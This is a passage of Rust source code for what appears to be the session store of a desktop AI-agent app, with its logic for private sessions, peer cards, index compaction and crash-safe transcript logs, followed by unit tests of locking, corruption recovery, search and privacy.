        if value["mode"] != "custom" || value["rules"]["worktreeOnDelete"] != true {
            return;
        }
        let path = Path::new(&removed.cwd);
        if !crate::workspace::managed_worktree_folder(&self.root, Path::new(removed.project()), path) {
            return;
        }
        let Some(identity) = checkout_identity(path) else { return };
        let file = self.root.join("cleanup-candidates.json");
        let Ok(_guard) = edit_guard(&file) else { return };
        let Ok(records) = read_json::<Vec<Value>>(&file) else { return };
        let mut entries = records.unwrap_or_default();
        entries.retain(|entry| entry["path"] != removed.cwd);
        entries.insert(0, identity);
        entries.truncate(512);
        let _ = write_json(&file, &json!(entries));
    }

    /// Newest first.
    pub fn sessions(&self) -> Vec<SessionMeta> {
        let mut sessions: Vec<_> = self.sessions.iter().filter(|s| !self.temporary.contains_key(&s.id)).chain(self.temporary.values()).cloned().collect();
        sessions.sort_by_key(|session| std::cmp::Reverse(session.updated));
        sessions
    }

    /// Lists the threads in a peer card in `peers`, kept current from now on, so SendMessage and `agent message` reach
    /// them over `socket`.
    pub fn publish_peers(&mut self, peers: &Path, socket: PathBuf) -> Result<(), String> {
        // Only this user may reach the sockets listed: a message reaches an agent. On Windows the folder takes the ACL
        // of the user's profile.
        let mut builder = fs::DirBuilder::new();
        #[cfg(unix)]
        std::os::unix::fs::DirBuilderExt::mode(&mut builder, 0o700);
        builder.recursive(true).create(peers).map_err(|error| format!("Cannot create {}: {error}", peers.display()))?;
        self.peer_card = Some((peers.join(format!("{}.json", std::process::id())), socket));
        self.write_peer_card();
        Ok(())
    }

    fn write_peer_card(&self) {
        let Some((card, socket)) = &self.peer_card else { return };
        let listed = self.sessions().into_iter().filter(|meta| !meta.archived && !meta.private).take(PEER_THREADS);
        let sessions: Vec<Value> = listed.map(|meta| json!({"session": meta.id, "title": meta.title, "cwd": meta.cwd, "busy": self.running.contains(&meta.id)})).collect();
        let text = json!({"pid": std::process::id(), "socket": socket, "sessions": sessions}).to_string();
        // Moved into place: a reader of a half-written card would find none of the threads.
        let temporary = card.with_extension("tmp");
        if let Err(error) = fs::write(&temporary, text).and_then(|()| fs::rename(&temporary, card)) {
            eprintln!("ade: cannot write {}: {error}", card.display());
        }
    }

    pub fn running(&self) -> &HashSet<String> {
        &self.running
    }

    pub fn unreachable(&self) -> &HashSet<String> {
        &self.unreachable
    }

    pub fn set_unreachable(&mut self, id: &str, unreachable: bool) {
        if unreachable {
            self.unreachable.insert(id.to_string());
        } else {
            self.unreachable.remove(id);
        }
    }

    /// Marks the session's turn running or ended, and keeps the computer awake while any runs.
    pub fn set_running(&mut self, id: &str, running: bool) {
        if running {
            self.running.insert(id.to_string());
        } else {
            self.running.remove(id);
        }
        self.write_peer_card();
        self.keep_awake();
    }

    /// Holds or lets go of the computer's wake as the running turns and the `keep_awake` setting say.
    pub fn keep_awake(&mut self) {
        if self.running.is_empty() || !self.settings(None).keep_awake {
            self.awake = None;
        } else if self.awake.is_none() {
            self.awake = crate::awake::hold().map_err(|error| eprintln!("ade: {error}")).ok();
        }
    }

    pub fn awake(&self) -> bool {
        self.awake.is_some()
    }

    /// Returning from Working takes precedence over an old drag position, without rewriting the other rows.
    fn return_from_working(&self, before: &SessionMeta, meta: &mut SessionMeta) {
        if (!before.working && before.wake.is_none()) || meta.working || meta.wake.is_some() {
            return;
        }
        let sidebar = &self.user["sidebar"];
        if sidebar["sidebarWorkingShelfEnabled"] == false || sidebar["boringSidebarEnabled"] == true {
            return;
        }
        let loose = |row: &SessionMeta| {
            row.section == Section::Active && !row.archived && !row.side && !(self.thread_groups_enabled() && row.extra.get("sidebar").is_some_and(|view| view["group"].is_string()))
        };
        if !loose(before) || !loose(meta) {
            return;
        }
        let first = self.sessions.iter().filter(|row| row.id != meta.id && loose(row)).map(crate::sidebar::place).min();
        if let Some(first) = first
            && crate::sidebar::place(meta) >= first
        {
            meta.order = Some(first.saturating_sub(1));
        }
    }

    pub fn save_session(&mut self, mut meta: SessionMeta) -> Result<(), String> {
        self.incompatible.check_session(&meta.id)?;
        // A stale view must not make an already private conversation durable again.
        if meta.private || self.temporary.contains_key(&meta.id) || crate::agents::attach::private_command(&meta.command) {
            meta.private = true;
            crate::agents::attach::require_private(&mut meta.command);
            meta.title = "Private session".into();
            if let Some(saved) = self.temporary.get(&meta.id) {
                keep_extensions(&mut meta.extra, &saved.extra);
            }
            let first = self.temporary.insert(meta.id.clone(), meta).is_none();
            if first {
                self.write_peer_card();
            }
            return Ok(());
        }
        let known = self.sessions.iter().position(|session| session.id == meta.id);
        let previous = known.map(|index| &self.sessions[index]);
        if let Some(saved) = previous {
            keep_extensions(&mut meta.extra, &saved.extra);
            self.return_from_working(saved, &mut meta);
        }
        if let Some((parent, groups)) = self.group_new_thread(&mut meta, previous) {
            self.incompatible.check_session(&parent.id)?;
            let index = self.sessions.iter().position(|session| session.id == parent.id).ok_or("The source session is no longer available.")?;
            let records = framed(&payloads(&[&parent, &meta])?);
            self.index.file.clone().append_with(&records, || self.set_key(None, &["sidebar", "threadGroups"], Some(groups)))?;
            self.sessions[index] = parent;
            self.written += 1;
        } else {
            self.index.append(std::slice::from_ref(&meta))?;
        }
        self.written += 1;
        match known {
            Some(index) => self.sessions[index] = meta,
            None => self.sessions.push(meta),
        }
        self.write_peer_card();
        self.compact_when_grown()
    }

    /// Rebind idle conversations together. Preserve session IDs and transcripts, but
    /// never carry approval state or a provider's old working directory to new code.
    pub fn recover_folders(&mut self, ids: &[String], old: &str, folder: &str, project: bool, scratch: bool) -> Result<(), String> {
        for id in ids {
            self.incompatible.check_session(id)?;
            if self.running.contains(id) || self.session(id).is_none_or(|m| m.cwd != old || m.private) {
                return Err("A session changed or is private. Reopen the folder before continuing.".into());
            }
        }
        let replacing = project && self.projects.iter().any(|p| p.path == old);
        if replacing {
            self.incompatible.check_project(old)?;
            self.incompatible.check_project(folder)?;
            if self.projects.iter().any(|p| p.path == folder) {
                return Err("That folder is already a project. Choose another folder.".into());
            }
        }
        let previous = self.sessions.clone();
        let projects = self.projects.clone();
        if let Some(record) = self.projects.iter_mut().find(|p| replacing && p.path == old) {
            // Path-bound overrides and opaque settings must neither vanish nor
            // become trusted in a new location. Leave such an entry at its old path.
            if record.extra.is_empty() && (record.settings.is_null() || record.settings.as_object().is_some_and(|settings| settings.is_empty())) {
                record.path = folder.to_owned();
            } else {
                self.projects.push(Project { path: folder.to_owned(), ..Project::default() });
            }
        }
        for item in self.sessions.iter_mut().filter(|m| ids.contains(&m.id)) {
            item.cwd = folder.to_owned();
            item.project = if scratch { crate::workspace::scratch_root(&self.root).to_string_lossy().into_owned() } else { String::new() };
            item.handoff |= !item.agent_session.is_empty();
            item.agent_session.clear();
            item.worktree_setup.clear();
            for key in ["setup_status", "setup_layout", "worktree_on_prompt"] {
                item.extra.remove(key);
            }
        }
        if let Err(error) = self.compact() {
            self.sessions = previous;
            self.projects = projects;
            return Err(error);
        }
        self.write_peer_card();
        Ok(())
    }

    /// Rewrites the index with one record per project and session: a temporary file, then a rename.
    fn compact(&mut self) -> Result<(), String> {
        let current = self.index.file.clone();
        let _guard = current.lock()?;
        let path = self.root.join("index.log");
        let mut bytes = framed(self.index.unknown.iter().map(|record| &record.bytes));
        bytes.extend(framed(&payloads(&self.projects)?));
        bytes.extend(framed(&payloads(&self.sessions)?));
        if let Some(layout) = &self.layout {
            bytes.extend(framed(&payloads(std::slice::from_ref(layout))?));
        }
        let file = replace(&path, |file| file.write_all(&bytes))?;
        self.index.file = Arc::new(LogFile { file, path, length: AtomicU64::new(bytes.len() as u64), failure: OnceLock::new() });
        self.written = self.live();
        Ok(())
    }

    /// The session's log and its records.
    pub fn open_session(&self, id: &str) -> Result<(Log, Vec<Record>), String> {
        if self.temporary.contains_key(id) {
            return Err("This session is private. No transcript was written. Use /export with a Markdown path to save a copy.".into());
        }
        self.incompatible.check_session(id)?;
        // Never recreate a disconnected store under the former mount point.
        let _guard = self.index.file.lock()?;
        let path = self.session_log(id);
        // A read-only view may show the readable prefix. Writers derive the next sequence from the last
        // readable record, so an unsupported tail would otherwise let them reuse a newer event's sequence.
        Log::open_checked::<Record>(&path, |records, unknown| {
            if unknown.last().is_some_and(|record| record.before == records.len()) || records.last().is_some_and(|record| record.seq == u64::MAX) {
                return Err(unsupported_history(&path));
            }
            Ok(())
        })
    }

    /// The coordinator's folder: `AGENTS.md` its rules, `CREW.md` its crew's, `NOTES.md` and `reports/`.
    pub fn coordinator_dir(&self, id: &str) -> PathBuf {
        self.root.join("coordinators").join(id)
    }

    pub fn session_log(&self, id: &str) -> PathBuf {
        self.root.join("sessions").join(format!("{id}.log"))
    }

    pub fn blobs(&self) -> PathBuf {
        self.root.join("blobs")
    }

    pub fn schedules(&self) -> &[crate::wake::Schedule] {
        &self.schedules
    }

    /// Replaces the schedules and writes `schedules.json`.
    pub fn save_schedules(&mut self, schedules: Vec<crate::wake::Schedule>) -> Result<(), String> {
        crate::wake::save_if_current(&self.root, Some(&self.schedules), &schedules)?;
        self.schedules = schedules;
        Ok(())
    }

    /// The schedules due at `now`, marked as run and written before any of them starts (mechanic 20).
    pub fn take_due(&mut self, now: u64) -> Result<Vec<crate::wake::Schedule>, String> {
        crate::wake::take_due(&self.root, &mut self.schedules, now)
    }
}

/// The whole records in the log at `path`, read only: unlike `Log::open` it never cuts a torn tail, since the session
/// may be appending to it right now. A missing or unreadable log has none.
pub fn read_records(path: &Path) -> Vec<Record> {
    try_read_records(path).unwrap_or_default()
}

fn unsupported_history(path: &Path) -> String {
    format!("Cannot read this session history in {}. Open it with a compatible Agent or restore its backup before continuing.", path.display())
}

/// Read history without attempting a repair. An absent log is normal for new
/// and server-backed sessions. An unreadable one must never look like a new chat.
pub fn try_read_records(path: &Path) -> Result<Vec<Record>, String> {
    wait_for_writer()?;
    let bytes = match fs::read(path) {
        Ok(bytes) => bytes,
        Err(error) if error.kind() == io::ErrorKind::NotFound => return Ok(Vec::new()),
        Err(error) => return Err(format!("Cannot read {}: {error}. Check the folder and file permissions before continuing.", path.display())),
    };
    let (records, _, _) = parse(&bytes);
    if records.is_empty() && !bytes.is_empty() {
        return Err(unsupported_history(path));
    }
    Ok(records)
}

pub fn now_ms() -> u64 {
    std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).expect("the clock is after 1970").as_millis() as u64
}

fn checkout_identity(path: &Path) -> Option<Value> {
    let pointer = path.join(".git");
    let info = pointer.symlink_metadata().ok()?;
    if !info.is_file() || info.len() > 8192 {
        return None;
    }
    let born = info.created().ok()?.duration_since(std::time::UNIX_EPOCH).ok()?.as_nanos().to_string();
    Some(json!({"path":path,"created":born,"git":fs::read_to_string(pointer).ok()?}))
}

pub fn checkout_was_deleted(root: &Path, path: &Path) -> bool {
    let Some(identity) = checkout_identity(path) else { return false };
    read_json::<Vec<Value>>(&root.join("cleanup-candidates.json")).ok().flatten().is_some_and(|records| records.contains(&identity))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::Event;

    #[test]
    #[cfg(target_os = "macos")]
    fn caffeinate_runs_while_any_turn_runs() {
        use std::process::{Command, Stdio};

        let mut store = Store::open(&temp_dir("caffeinate")).unwrap();
        let alive = |pid: u32| Command::new("kill").args(["-0", &pid.to_string()]).stderr(Stdio::null()).status().unwrap().success();
        store.set_running("a", true);
        store.set_running("b", true);
        let pid = store.awake.as_ref().map(crate::awake::Hold::pid).expect("caffeinate started");
        assert!(alive(pid));
        store.set_running("a", false);
        assert_eq!(store.awake.as_ref().map(crate::awake::Hold::pid), Some(pid), "b still works");
        store.set_running("b", false);
        assert!(store.awake.is_none() && !alive(pid), "caffeinate outlived the last turn");
        store.set_running("c", true);
        store.change_settings(None, |settings| settings.keep_awake = false).unwrap();
        store.keep_awake();
        assert!(!store.awake(), "keep_awake off lets the Mac sleep while a turn runs");
        store.set_running("d", true);
        assert!(!store.awake());
    }

    /// Every `Event` variant by its stored name: the released fixtures hold one record of each.
    const EVENT_TYPES: [&str; 22] = [
        "user",
        "agent_text",
        "agent_image",
        "thought",
        "tool_call",
        "tool_update",
        "plan",
        "permission",
        "question",
        "answered",
        "usage",
        "commands",
        "config",
        "mode",
        "title",
        "notice",
        "compacted",
        "error",
        "started",
        "wrote",
        "turn_start",
        "turn_end",
    ];

    /// The store folder of each released format under `tests/fixtures/store/`.
    fn fixtures() -> Vec<PathBuf> {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../tests/fixtures/store");
        let mut versions: Vec<PathBuf> = fs::read_dir(dir).unwrap().map(|entry| entry.unwrap().path()).collect();
        versions.sort();
        versions
    }

    /// Writes the fixture of this build's format under its version; run once per release that changes the format:
    /// `cargo test write_the_store_fixture -- --ignored`.
    #[test]
    #[ignore = "writes tests/fixtures/store/<version>"]
    fn write_the_store_fixture() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../tests/fixtures/store").join(env!("CARGO_PKG_VERSION"));
        let _ = fs::remove_dir_all(&dir);
        let mut store = Store::open(&dir).unwrap();
        store.save_project(Project { path: "/code/app".into(), name: "App".into(), ..Project::default() }).unwrap();
        let meta = SessionMeta { id: "fixture".into(), cwd: "/code/app".into(), title: "Fixture".into(), updated: 1, ..SessionMeta::default() };
        store.save_session(meta).unwrap();
        store.save_layout(json!({})).unwrap();
        let (mut log, _) = store.open_session("fixture").unwrap();
        let records: Vec<Record> = EVENT_TYPES.iter().zip(0..).map(|(kind, seq)| Record { seq, at: seq, event: serde_json::from_value(serde_json::json!({"type": kind})).unwrap() }).collect();
        log.append(&records).unwrap();
    }

    #[test]
    fn every_released_store_format_still_opens_with_every_record() {
        let released = fixtures();
        assert!(!released.is_empty(), "no store fixture");
        for fixture in released {
            let dir = temp_dir(&format!("fixture-{}", fixture.file_name().unwrap().to_string_lossy()));
            fs::create_dir_all(dir.join("sessions")).unwrap();
            fs::copy(fixture.join("index.log"), dir.join("index.log")).unwrap();
            fs::copy(fixture.join("sessions/fixture.log"), dir.join("sessions/fixture.log")).unwrap();
            let store = Store::open(&dir).unwrap();
            assert!(store.index.unknown.is_empty(), "{}: index records this build cannot read", fixture.display());
            assert_eq!((store.projects().len(), store.sessions()[0].title.as_str()), (1, "Fixture"));
            let (log, records) = store.open_session("fixture").unwrap();
            assert!(log.unknown.is_empty(), "{}: an event this build cannot read, a renamed Event variant?", fixture.display());
            let kinds: Vec<String> = records.iter().map(|record| serde_json::to_value(&record.event).unwrap()["type"].as_str().unwrap().to_string()).collect();
            assert_eq!(kinds, EVENT_TYPES, "{}", fixture.display());
        }
    }

    pub(super) fn temp_dir(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("ade-store-{name}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        dir
    }

    #[test]
    fn a_search_finds_a_word_in_a_closed_session_even_across_two_reply_chunks() {
        let root = temp_dir("search");
        let user = |seq, text: &str| Record { seq, at: 0, event: Event::User { text: text.into(), attachments: Vec::new() } };
        let write = |id: &str, records: &[Record]| Log::open::<Record>(&root.join("sessions").join(format!("{id}.log"))).unwrap().0.append(records).unwrap();
        write("asked", &[user(0, "first line\nwhy does the Flaky test fail"), text(1, "no idea")]);
        write("replied", &[user(0, "look"), text(1, "the flaky te"), text(2, "st is fixed\nbye"), Record { seq: 3, at: 0, event: Event::TurnStart }]);
        write("other", &[user(0, "nothing here")]);
        write("retired", &[user(0, "flaky test"), text(1, "flaky test"), Record { seq: 2, at: 0, event: Event::Rewind { from: 0 } }]);
        fs::write(root.join("sessions/broken.log"), b"broken flaky test").unwrap();
        // The CLI keeps the messages of a session it serves, one journal for each.
        let journal = root.join("cli.jsonl");
        fs::write(&journal, "{\"type\":\"message\",\"message\":{\"role\":\"assistant\",\"content\":[{\"type\":\"text\",\"text\":\"Hm.\\nA flaky test, served.\"}]}}\n").unwrap();
        let journals = [("served".to_string(), journal.clone()), ("asked".into(), journal), ("gone".into(), root.join("gone.jsonl"))];
        assert!(search_sessions(&root, &[], "  ").is_empty());
        let mut hits = search_sessions(&root, &journals, " FLAKY TEST ");
        hits.sort();
        assert_eq!(hits, [("asked".into(), "why does the Flaky test fail".into()), ("replied".into(), "the flaky test is fixed".into()), ("served".into(), "A flaky test, served.".into())]);
        assert!(search_sessions(&root, &journals, "absent").is_empty());
        assert!(search_sessions(&temp_dir("search-empty"), &[], "flaky").is_empty(), "no sessions folder yet");
    }

    fn text(seq: u64, text: &str) -> Record {
        Record { seq, at: 0, event: Event::AgentText { text: text.into() } }
    }

    #[test]
    fn queued_appends_land_in_order_before_the_log_is_read_again() {
        let dir = temp_dir("queued");
        let path = dir.join("s.log");
        let (log, _) = Log::open::<Record>(&path).unwrap();
        let records: Vec<Record> = (0..200).map(|seq| text(seq, &format!("chunk {seq}"))).collect();
        for record in &records {
            log.append_queued(std::slice::from_ref(record)).unwrap();
        }
        log.sync_queued();
        assert_eq!(read_records(&path), records);
        assert_eq!(Log::open::<Record>(&path).unwrap().1, records);
    }

    #[cfg(unix)]
    #[test]
    fn sync_reports_a_partial_queued_write_and_preserves_the_committed_prefix() {
        const CHILD: &str = "ADE_TEST_STORE_LIMIT";
        if std::env::var_os(CHILD).is_none() {
            let exe = std::env::current_exe().unwrap();
            let result = std::process::Command::new(exe).args(["--exact", "store::tests::sync_reports_a_partial_queued_write_and_preserves_the_committed_prefix"]).env(CHILD, "1").output().unwrap();
            assert!(result.status.success(), "{}\n{}", String::from_utf8_lossy(&result.stdout), String::from_utf8_lossy(&result.stderr));
            return;
        }
        let path = temp_dir("limited").join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        let first = text(0, "already committed");
        log.append(std::slice::from_ref(&first)).unwrap();
        log.sync().unwrap();
        let expected = fs::read(&path).unwrap();
        let limit = expected.len() as libc::rlim_t + 4;
        // Only this test process: simulate a file that cannot grow past half a frame header.
        // SAFETY: SIG_IGN and the rlimit are valid for these calls.
        unsafe {
            assert_ne!(libc::signal(libc::SIGXFSZ, libc::SIG_IGN), libc::SIG_ERR);
            assert_eq!(libc::setrlimit(libc::RLIMIT_FSIZE, &libc::rlimit { rlim_cur: limit, rlim_max: limit }), 0);
        }
        log.append_queued(&[text(1, "interrupted")]).unwrap();
        assert!(log.sync().is_err());
        assert!(log.append_queued(&[text(2, "would leave a gap")]).is_err());
        assert_eq!(fs::read(&path).unwrap(), expected);
        let (_, read) = Log::open::<Record>(&path).unwrap();
        assert_eq!(read, [first]);
    }

    #[test]
    fn a_private_editor_draft_is_session_scoped_and_freed_at_delete() {
        let home = temp_dir("private-editor");
        let mut store = Store::open(&home).unwrap();
        let session = SessionMeta { id: "temporary".into(), private: true, ..SessionMeta::default() };
        assert!(store.private_editor_drafts("temporary").is_err());
        store.save_session(session.clone()).unwrap();
        let drafts = store.private_editor_drafts("temporary").unwrap();
        let weak = Arc::downgrade(&drafts);
        drafts.lock().unwrap().entry(home.clone()).or_default().insert("notes".into(), EditorDraft { text: "private text".into(), revision: "sample".into() });
        drop(drafts);
        store.compact().unwrap();
        assert_eq!(store.private_editor_drafts("temporary").unwrap().lock().unwrap()[&home]["notes"].text, "private text");
        store.delete_session("temporary").unwrap();
        assert!(weak.upgrade().is_none());
        store.save_session(session).unwrap();
        assert!(store.private_editor_drafts("temporary").unwrap().lock().unwrap().is_empty());
        assert!(!home.join("editor-drafts").exists());
        assert!(!String::from_utf8_lossy(&fs::read(home.join("index.log")).unwrap()).contains("private text"));
    }

    #[test]
    fn temporary_metadata_survives_compaction_in_memory_only() {
        let home = temp_dir("private-metadata");
        let mut store = Store::open(&home).unwrap();
        let original = SessionMeta { id: "original".into(), draft: "saved".into(), ..SessionMeta::default() };
        store.save_session(original.clone()).unwrap();
        let private = SessionMeta {
            private: true,
            command: vec!["agent".into(), "serve".into(), "--".into(), "name".into()],
            draft: "private draft".into(),
            agent_session: "private-cli".into(),
            ..original.clone()
        };
        store.save_session(private.clone()).unwrap();
        store.save_session(SessionMeta { private: false, draft: "private stale".into(), ..private }).unwrap();
        let another = SessionMeta { id: "other".into(), command: vec!["agent".into(), "serve".into(), "--no-session".into()], draft: "private start".into(), ..SessionMeta::default() };
        store.save_session(another).unwrap();
        store.publish_peers(&home.join("peers"), home.join("demo.sock")).unwrap();
        let card = store.peer_card.as_ref().unwrap().0.clone();
        let public: Value = serde_json::from_slice(&std::fs::read(card).unwrap()).unwrap();
        assert_eq!(public["sessions"], json!([]));
        store.compact().unwrap();
        assert_eq!(store.sessions().len(), 2);
        assert!(store.session("other").unwrap().private);
        assert_eq!(store.session("original").unwrap().draft, "private stale");
        assert_eq!(store.session("original").unwrap().command, ["agent", "serve", "--no-session", "--", "name"]);
        assert!(store.open_session("other").is_err());
        let index = std::fs::read(home.join("index.log")).unwrap();
        assert!(!String::from_utf8_lossy(&index).contains("private"));
        store.delete_session("other").unwrap();
        assert!(store.session("other").is_none());
        drop(store);
        assert_eq!(Store::open(&home).unwrap().sessions(), vec![original]);
    }

    #[test]
    fn a_busy_index_rejects_an_edit_and_deletion_without_changing_memory_or_disk() {
        let dir = temp_dir("busy-index");
        let mut store = Store::open(&dir).unwrap();
        let first = SessionMeta { id: "s1".into(), ..SessionMeta::default() };
        store.save_session(first.clone()).unwrap();
        store.open_session("s1").unwrap().0.append(&[text(0, "saved")]).unwrap();
        let index = File::open(dir.join("index.log")).unwrap();
        let lock = exclusive(&index, &dir.join("index.log")).unwrap();
        assert!(store.save_session(SessionMeta { title: "would be lost".into(), ..first.clone() }).is_err());
        assert!(store.delete_session("s1").is_err());
        assert_eq!(store.session("s1").unwrap().title, first.title);
        assert!(store.session_log("s1").exists());
        drop(lock);
        assert_eq!(Store::open(&dir).unwrap().session("s1").unwrap().title, first.title);
        store.delete_session("s1").unwrap();
        assert!(Store::open(&dir).unwrap().session("s1").is_none());
    }

    #[test]
    fn an_outdated_writer_cannot_lose_newer_records_when_the_index_is_compacted() {
        let dir = temp_dir("stale-store");
        let mut stale = Store::open(&dir).unwrap();
        let mut first = Store::open(&dir).unwrap();
        let update = |title: &str| SessionMeta { id: "a".into(), title: title.into(), ..SessionMeta::default() };
        first.save_session(update("saved")).unwrap();
        assert!(stale.compact().is_err());
        let mut other = Store::open(&dir).unwrap();
        first.compact().unwrap();
        assert!(other.save_session(update("stale")).is_err());
        assert_eq!(Store::open(&dir).unwrap().session("a").unwrap().title, "saved");
    }

    #[test]
    fn a_replaced_transcript_cannot_be_confirmed_through_its_old_handle() {
        let dir = temp_dir("replaced-before-sync");
        let path = dir.join("s.log");
        let (log, _) = Log::open::<Record>(&path).unwrap();
        let old = text(0, "old");
        let new = text(0, "new");
        log.append_queued(std::slice::from_ref(&old)).unwrap();
        wait_for_writer().unwrap();
        let moved = dir.join("previous.log");
        fs::rename(&path, &moved).unwrap();
        let (mut other, _) = Log::open::<Record>(&path).unwrap();
        other.append(std::slice::from_ref(&new)).unwrap();
        other.sync().unwrap();
        assert_eq!(fs::metadata(&path).unwrap().len(), fs::metadata(&moved).unwrap().len());
        assert!(log.sync().is_err());
        assert_eq!(read_records(&path), [new]);
        assert_eq!(read_records(&moved), [old]);
    }

    #[test]
    fn a_transcript_is_read_and_searched_while_a_writer_holds_it() {
        let dir = temp_dir("read-while-written");
        let path = dir.join("sessions").join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        let record = text(0, "a streamed reply");
        log.append(std::slice::from_ref(&record)).unwrap();
        let lock = log.file.lock().unwrap();
        assert_eq!(try_read_records(&path).unwrap(), std::slice::from_ref(&record));
        assert_eq!(search_sessions(&dir, &[], "streamed").len(), 1);
        // Both kinds of lock keep the other writer out, and give way once dropped.
        let other = File::open(&path).unwrap();
        assert!(writing(&other, &path).is_err() && exclusive(&other, &path).is_err());
        drop(lock);
        let whole = exclusive(&other, &path).unwrap();
        assert!(log.file.lock().is_err());
        drop(whole);
        log.append(&[text(1, "more")]).unwrap();
    }

    #[test]
    fn a_busy_transcript_can_be_confirmed_once_the_other_writer_releases_it() {
        let path = temp_dir("busy-before-sync").join("s.log");
        let (log, _) = Log::open::<Record>(&path).unwrap();
        let record = text(0, "queued");
        log.append_queued(std::slice::from_ref(&record)).unwrap();
        wait_for_writer().unwrap();
        let busy = File::open(&path).unwrap();
        busy.try_lock().unwrap();
        assert!(log.sync().is_err());
        busy.unlock().unwrap();
        log.sync().unwrap();
        assert_eq!(read_records(&path), [record]);
    }

    #[test]
    #[cfg(unix)]
    fn a_transcript_reopens_even_if_a_concurrent_fork_still_holds_its_descriptor() {
        let path = temp_dir("inherited-transcript").join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        let direct = text(0, "direct");
        let queued = text(1, "queued");
        // A fork between acquiring the lock and releasing it shares this open file description until exec.
        let inherited = log.file.file.try_clone().unwrap();
        log.append(std::slice::from_ref(&direct)).unwrap();
        log.append_queued(std::slice::from_ref(&queued)).unwrap();
        log.sync().unwrap();
        drop(log);
        let (mut resumed, history) = Log::open::<Record>(&path).unwrap();
        assert_eq!(history, [direct, queued]);
        let next = text(2, "resumed");
        resumed.append(std::slice::from_ref(&next)).unwrap();
        resumed.sync().unwrap();
        assert_eq!(read_records(&path), [history, vec![next]].concat());
        drop(inherited);
    }

    #[test]
    fn a_turn_barrier_and_a_stream_never_race_the_same_descriptor() {
        let path = temp_dir("concurrent-confirmation").join("s.log");
        let (log, _) = Log::open::<Record>(&path).unwrap();
        let records = (0..100).map(|seq| text(seq, "line")).collect::<Vec<_>>();
        std::thread::scope(|scope| {
            scope.spawn(|| {
                for record in &records {
                    log.append_queued(std::slice::from_ref(record)).unwrap();
                }
            });
            for _ in 0..10 {
                log.sync().unwrap();
            }
        });
        log.sync().unwrap();
        assert_eq!(read_records(&path), records);
    }

    #[test]
    fn a_direct_append_waits_for_queued_records_on_the_same_log() {
        let path = temp_dir("mixed-queue").join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        let records = (0..100).map(|seq| text(seq, "line")).collect::<Vec<_>>();
        for pair in records.as_chunks::<2>().0 {
            log.append_queued(&pair[..1]).unwrap();
            log.append(&pair[1..]).unwrap();
        }
        log.sync().unwrap();
        assert_eq!(read_records(&path), records);
    }

    #[test]
    fn a_torn_last_record_is_cut_and_every_whole_record_comes_back() {
        let dir = temp_dir("torn");
        let path = dir.join("s.log");
        let records: Vec<Record> = (0..5).map(|seq| text(seq, &format!("chunk {seq}"))).collect();
        let (mut log, read) = Log::open::<Record>(&path).unwrap();
        assert!(read.is_empty());
        log.append(&records).unwrap();
        drop(log);

        let whole = fs::metadata(&path).unwrap().len();
        let last = serde_json::to_vec(&records[4]).unwrap().len() as u64 + 8;
        let file = OpenOptions::new().write(true).open(&path).unwrap();
        file.set_len(whole - last / 2).unwrap();

        let (mut log, read) = Log::open::<Record>(&path).unwrap();
        assert_eq!(read, records[..4]);
        assert_eq!(fs::metadata(&path).unwrap().len(), whole - last);
        log.append(&[text(4, "again")]).unwrap();
        let (_, read) = Log::open::<Record>(&path).unwrap();
        assert_eq!(read.len(), 5);
        assert_eq!(read[4], text(4, "again"));
    }

    #[test]
    fn a_corrupt_checksum_ends_the_log_there() {
        let dir = temp_dir("crc");
        let path = dir.join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        log.append(&[text(0, "a"), text(1, "b")]).unwrap();
        drop(log);
        let mut bytes = fs::read(&path).unwrap();
        let last = bytes.len() - 2;
        bytes[last] ^= 0xff;
        fs::write(&path, &bytes).unwrap();
        let (_, read) = Log::open::<Record>(&path).unwrap();
        assert_eq!(read, [text(0, "a")]);
    }

    fn from_the_future(record: &impl Serialize, value: &str) -> serde_json::Value {
        serde_json::from_str(&serde_json::to_string(record).unwrap().replace(value, "from_the_future")).unwrap()
    }

    #[test]
    fn a_record_this_build_cannot_read_is_skipped_and_kept() {
        let dir = temp_dir("unknown");
        let path = dir.join("s.log");
        let (mut log, _) = Log::open::<serde_json::Value>(&path).unwrap();
        let future = from_the_future(&text(1, "b"), "agent_text");
        log.append(&[serde_json::to_value(text(0, "a")).unwrap(), future, serde_json::to_value(text(2, "c")).unwrap()]).unwrap();
        drop(log);
        let length = fs::metadata(&path).unwrap().len();
        let (_, read) = Log::open::<Record>(&path).unwrap();
        assert_eq!(read, [text(0, "a"), text(2, "c")]);
        assert_eq!(fs::metadata(&path).unwrap().len(), length);
        assert!(!dir.join("s.log.corrupt").exists());
    }

    #[test]
    fn a_corrupt_record_mid_file_is_copied_aside_before_the_cut() {
        let dir = temp_dir("mid");
        let path = dir.join("s.log");
        let (mut log, _) = Log::open::<Record>(&path).unwrap();
        log.append(&[text(0, "a"), text(1, "b"), text(2, "c")]).unwrap();
        drop(log);
        let mut bytes = fs::read(&path).unwrap();
        bytes[8] ^= 0xff;
        fs::write(&path, &bytes).unwrap();
        let (_, read) = Log::open::<Record>(&path).unwrap();
        assert!(read.is_empty());
        assert_eq!(fs::read(dir.join("s.log.corrupt")).unwrap(), bytes);
    }

    #[test]
    fn a_session_with_only_newer_events_is_not_resumed_as_an_empty_chat() {
        let dir = temp_dir("future-session-events");
        let store = Store::open(&dir).unwrap();
        let path = store.session_log("s1");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        log.append(&[json!({"seq":7,"at":10,"event":{"type":"future_event"}})]).unwrap();
        drop(log);
        let original = fs::read(&path).unwrap();
        assert!(try_read_records(&path).is_err());
        assert!(store.open_session("s1").is_err());
        assert_eq!(fs::read(&path).unwrap(), original);
    }

    #[test]
    fn a_newer_last_event_keeps_its_sequence_number_and_the_readable_prefix() {
        let dir = temp_dir("future-tail");
        let store = Store::open(&dir).unwrap();
        let path = store.session_log("s1");
        let (mut log, _) = Log::open::<Value>(&path).unwrap();
        let first = text(0, "earlier");
        let unknown = from_the_future(&text(1, "newer"), "agent_text");
